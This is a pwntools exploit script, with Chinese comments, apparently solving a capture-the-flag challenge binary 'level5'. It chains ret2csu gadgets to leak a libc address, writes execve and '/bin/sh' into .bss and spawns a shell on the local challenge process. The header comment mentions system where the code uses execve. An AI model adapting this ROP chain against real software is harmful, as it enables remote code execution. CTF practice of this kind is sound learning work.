#!/usr/bin/env python3
# HITCON CTF 2016 level5 (x86-64) —— ret2csu
# 没有 pop rdi/rsi/rdx，用 __libc_csu_init 里的两段 gadget 调用 write/read，
# 泄露 write 地址算出 libc 基址，再把 system 和 "/bin/sh" 读进 .bss，最后 call 过去。
from pwn import *

context.update(arch="amd64", os="linux", log_level="info")

BIN = "./level5"
elf = ELF(BIN, checksec=False)
libc = ELF("/lib/x86_64-linux-gnu/libc.so.6", checksec=False)

CSU_END = 0x40061A      # pop rbx; pop rbp; pop r12; pop r13; pop r14; pop r15; ret
CSU_FRONT = 0x400600    # mov rdx,r13; mov rsi,r14; mov edi,r15d; call [r12+rbx*8]
MAIN = elf.symbols["main"]
WRITE_GOT = elf.got["write"]
READ_GOT = elf.got["read"]
BSS = elf.bss() + 0x800


def csu(rbx, rbp, r12, r13, r14, r15, last):
    """调用 [r12+rbx*8]，参数 rdi=r15d, rsi=r14, rdx=r13，返回地址为 last"""
    payload = b"A" * 0x88
    payload += p64(CSU_END)
    payload += p64(rbx) + p64(rbp) + p64(r12) + p64(r13) + p64(r14) + p64(r15)
    payload += p64(CSU_FRONT)
    payload += b"B" * 0x38          # add rsp,8 + 6 个 pop 的占位
    payload += p64(last)
    return payload


def main():
    p = process(BIN)
    p.recvuntil(b"Hello, World\n")

    # 1) write(1, write@got, 8) 泄露 libc
    p.send(csu(0, 1, WRITE_GOT, 8, WRITE_GOT, 1, MAIN))
    leak = u64(p.recvn(8))
    libc_base = leak - libc.symbols["write"]
    execve = libc_base + libc.symbols["execve"]
    log.success("write = %#x, libc base = %#x, execve = %#x", leak, libc_base, execve)

    # 2) read(0, bss, 16) 写入 execve 地址和 "/bin/sh"
    p.recvuntil(b"Hello, World\n")
    p.send(csu(0, 1, READ_GOT, 16, BSS, 0, MAIN))
    p.send(p64(execve) + b"/bin/sh\x00")

    # 3) 调用 bss 处的 execve("/bin/sh")
    p.recvuntil(b"Hello, World\n")
    p.send(csu(0, 1, BSS, 0, 0, BSS + 8, MAIN))

    sleep(0.3)
    p.sendline(b"id; echo PWNED_LEVEL5; exit")
    print(p.recvall(timeout=3).decode("latin-1"))


if __name__ == "__main__":
    main()
